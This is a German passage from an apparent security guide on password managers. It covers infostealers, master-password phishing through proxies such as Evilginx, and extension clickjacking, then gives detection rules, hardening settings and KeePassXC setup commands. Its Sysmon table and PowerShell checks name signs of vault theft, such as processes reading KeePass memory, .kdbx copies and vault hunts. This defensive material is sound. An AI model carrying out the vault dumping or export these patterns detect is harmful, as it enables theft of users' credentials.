Ein *Infostealer* ist Schadsoftware, die in wenigen Sekunden Browser-Passwörter, Cookies, Wallets und interessante Dateien einsammelt und an den Angreifer schickt. Sie kommt über gecrackte Programme, gefälschte Updates und Seiten, die dich auffordern, einen Befehl einzufügen.

Mit einem eigenständigen, **gesperrten** Passwort-Manager findet sie nur einen verschlüsselten Tresor. Ist der Tresor offen oder zeichnet ein Keylogger das Hauptpasswort auf, fällt der Schutz weg. Deshalb zählt die automatische Sperre genauso viel wie die Verschlüsselung. Gestohlene Cookies öffnen Konten außerdem ohne Nachfrage. Nach einer Infektion musst du auch die Sitzungen beenden.

### Phishing des Hauptpassworts

Eine Seite kopiert die Anmeldung des Dienstes und fragt nach Hauptpasswort und Code. Der Köder ist fast immer ein Alarm: „Tresor gehackt, sofort prüfen“. Mit einem [Proxy](/de/artikel/proxy/) wie Evilginx gibt der Angreifer die Daten an die echte Seite weiter und behält die Sitzung, auch wenn ein sechsstelliger Code verlangt wird.

In einem autorisierten Test misst man, wie viele Leute die Nachricht melden, und eingegebene Passwörter werden nicht gespeichert. Zur Abwehr gilt eine Regel: Das Hauptpasswort gibst du nur in der App oder in der Erweiterung ein, nie auf einer Seite, die du über einen Link geöffnet hast. Passkeys und Hardware-Schlüssel stoppen diesen Angriff, weil sie an die echte Adresse gebunden sind. Die übrigen Mittel stehen im Leitfaden zu Phishing.

### Clickjacking bei Erweiterungen

2025 hat der Forscher Marek Tóth gezeigt, dass eine bösartige Seite das Fenster unsichtbar machen kann, das die Erweiterung in die Seite einblendet. Du glaubst, einen Cookie-Hinweis zu schließen, und bestätigst in Wahrheit das Ausfüllen deiner Daten. Die Meldung VU#516608 des CERT/CC bestätigt das Problem für mehrere Produkte: Sie rät, Browser und Erweiterung zu aktualisieren und bei Bedarf das automatische Ausfüllen einzuschränken.

Die Grundlage des Angriffs ist dieselbe wie beim klassischen Clickjacking. Hier gehört das Fenster aber zur Seite selbst, deshalb reichen die Schutzmaßnahmen gegen iframes nicht aus.

## Wie du einen Angriff auf einen Passwort-Manager erkennst

Das nützliche Signal ist fast immer dasselbe: Ein Programm, das nichts damit zu tun hat, greift auf den Tresor, die Konfiguration oder den Prozess zu.

| Worauf achten | Wo | Warum |
| --- | --- | --- |
| Ein Prozess, der `KeePass.exe` öffnet, um den Speicher zu lesen | Sysmon, Ereignis 10 | Abbild oder Extraktion des Schlüssels |
| Erstellung von `.kdbx`, `.dmp` oder `export.xml` in ungewöhnlichen Ordnern | Sysmon, Ereignis 11 | Kopie des Tresors oder Export |
| Suche nach `*.kdbx` über die Kommandozeile | Sysmon, Ereignis 1 | Jagd nach Tresoren |
| Fehlgeschlagene Entschlüsselung in Chrome | Anwendungsprotokoll, Quelle Chrome, Ereignis 257 | Ein anderes Programm versucht, die Daten zu lesen |
| Zugriff auf den Online-Tresor von einem neuen Gerät | Protokoll des Dienstes | Hauptpasswort oder Sitzung gestohlen |

```powershell
# Trigger, die in den Benutzerkonfigurationen übrig geblieben sind
Get-ChildItem C:\Users\*\AppData\Roaming\KeePass\KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-String -Pattern '<Trigger>'
# Fehlgeschlagene Prüfungen des Chrome-Schutzes
Get-WinEvent -FilterHashtable @{LogName='Application'; ProviderName='Chrome'; Id=257} -ErrorAction SilentlyContinue
```

Der erste Befehl sollte leer bleiben. Findest du dort eine Zeile, prüfe, ob den Trigger der Benutzer angelegt hat. Ereignis 257 kann auch von einem Profil stammen, das auf einen anderen Computer verschoben wurde: Das ist ein Hinweis, kein Urteil.

Eine einfache Falle: Leg auf einer Freigabe eine gefälschte Datei `.kdbx` mit glaubwürdigem Namen ab und richte einen Alarm ein, wenn jemand sie liest. Eigentlich hat niemand einen Grund, sie zu öffnen.

## Wie du den Passwort-Tresor schützt

Für dich, nach Wichtigkeit sortiert:

1. **Langes Hauptpasswort, das du nirgends sonst benutzt.** Sechs zufällige Wörter aus einem Programm, keine bekannte Redewendung.
2. **Bestätigung in zwei Schritten** für das Konto des Managers und für die E-Mail, über die es sich wiederherstellen lässt.
3. **Automatische Sperre** nach wenigen Minuten und wenn du den Laptop zuklappst.
4. **Updates** für Programm, Erweiterung und Browser.
5. **Keine Wiederherstellungsphrasen** von Krypto-Wallets im Tresor.
6. **Eine Sicherungskopie** des Tresors, verschlüsselt, auf einem getrennten Datenträger.

Für ein Unternehmen kommen dazu: KeePass 2.54 oder neuer überall, eine Liste erlaubter Erweiterungen im Browser, Benutzer ohne Administratorrechte und eine regelmäßige Suche nach `.kdbx` in den Freigaben. Trigger kannst du für alle mit der [vorgegebenen Konfigurationsdatei](https://keepass.info/help/kb/config_enf.html) abschalten, `KeePass.config.enforced.xml`, im Programmordner:

```xml
<?xml version="1.0" encoding="utf-8"?>
<Configuration xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <Application>
    <TriggerSystem>
      <Enabled>false</Enabled>
    </TriggerSystem>
  </Application>
</Configuration>
```

Ist ein Tresor schon abgeflossen, reicht es **nicht**, das Hauptpasswort zu ändern: Wer die alte Kopie hat, greift mit dem alten Passwort an. Du musst die Passwörter ändern, die darin stehen, am besten zuerst E-Mail, Bank und Behörden. Den Rest findest du im Leitfaden zu Datenlecks.

## Wie du einen Passwort-Manager Schritt für Schritt einrichtest

Du musst nicht am ersten Tag alles umziehen: Fang mit den Konten an, die zählen.

1. **Wähle einen** aus der Tabelle oben und lade ihn von der offiziellen Seite herunter.
2. **Lege das Hauptpasswort an** aus sechs zufälligen Wörtern. Schreib es auf einen Zettel und verwahre ihn in einer verschlossenen Schublade, bis du es auswendig kannst.
3. **Richte die Wiederherstellung ein** und aktiviere die Bestätigung in zwei Schritten.
4. **Installiere App und Erweiterung** auf Handy und Computer und stell die automatische Sperre ein.
5. **Importiere die Browser-Passwörter.** Die exportierte Datei (CSV) ist im Klartext: Importiere sie, dann lösche sie und leere den Papierkorb.
6. **Ändere die wichtigen Passwörter**: zuerst die E-Mail, dann Bank, Social Media und Shops mit gespeicherter Karte. Lass sie mit 20 Zeichen generieren.
7. **Schalte das Speichern im Browser ab**, damit nicht zwei getrennte Tresore entstehen.
8. **Übertrag die übrigen Seiten** nach und nach, sobald du dich dort anmeldest.

Mit KeePassXC kannst du die ersten Schritte auch im Terminal machen:

```bash
# Sechs zufällige Wörter für das Hauptpasswort
keepassxc-cli diceware -W 6
# Legt den Tresor an und fragt nach dem Passwort
keepassxc-cli db-create -p Vault.kdbx
# Fügt ein Konto mit einem generierten 24-Zeichen-Passwort hinzu
keepassxc-cli add -u james.miller --url https://intranet.example -g -L 24 Vault.kdbx Intranet
# Zeigt Schutzart und Anzahl schwacher Passwörter
keepassxc-cli db-info Vault.kdbx
```

In unserem Test mit Version 2.7.6 hat `db-create` die AES-basierte KDF mit einer Million Durchläufen benutzt. Willst du Argon2, das gegen Grafikkarten widerstandsfähiger ist, lege den Tresor in der Oberfläche an und prüfe die Verschlüsselungseinstellungen.

## Häufige Fragen zu Passwort-Managern

### Lieber Browser oder eigenes Programm?

Der Browser reicht völlig, wenn du ihn aktuell hältst, das Gerät sperrst und immer im selben Ökosystem bleibst. Ein eigenes Programm ist besser bei verschiedenen Geräten, Passwörtern, die du teilen willst, oder bei einer Arbeit, bei der der Windows-Benutzer ein Ziel ist, weil das Programm ein eigenes Passwort und eine eigene Sperre hat.

### Kann man Passwörter in ein Notizbuch schreiben?

Ja, das ist weniger abwegig, als es klingt. Ein Notizbuch wird nicht aus dem Internet gestohlen. Es geht verloren, verbrennt oder wird von jemandem gelesen, der in dein Haus kommt, und es warnt dich nicht, wenn eine Seite gefälscht ist. Für jemanden, der kein Programm nutzt, ist das vertretbar, solange die Passwörter verschieden sind und das Notizbuch verschlossen zu Hause liegt, weit weg vom Computer. Schreib nicht „Bank-Passwort“ dazu, sondern einen Hinweis, den nur du verstehst.

### Gehören Bestätigungscodes in denselben Tresor?

Bequem ist es, und es bleibt viel besser als gar keine Codes. Wer den Tresor öffnet, hat aber Passwort und Code zusammen. Für E-Mail, Bank und den Passwort-Manager selbst hältst du den zweiten Faktor lieber raus: einen Hardware-Schlüssel oder eine eigene App.

## Quellen

- [NCSC: Was das Centre über Passwort-Manager denkt](https://www.ncsc.gov.uk/blog-post/what-does-ncsc-think-password-managers)
- [NVD: CVE-2023-32784, Hauptpasswort von KeePass im Speicher](https://nvd.nist.gov/vuln/detail/CVE-2023-32784)
- [Hashcat: Hash-Typen, mit dem Test von HackITA an erfundenen Tresoren](https://hashcat.net/wiki/doku.php?id=example_hashes)
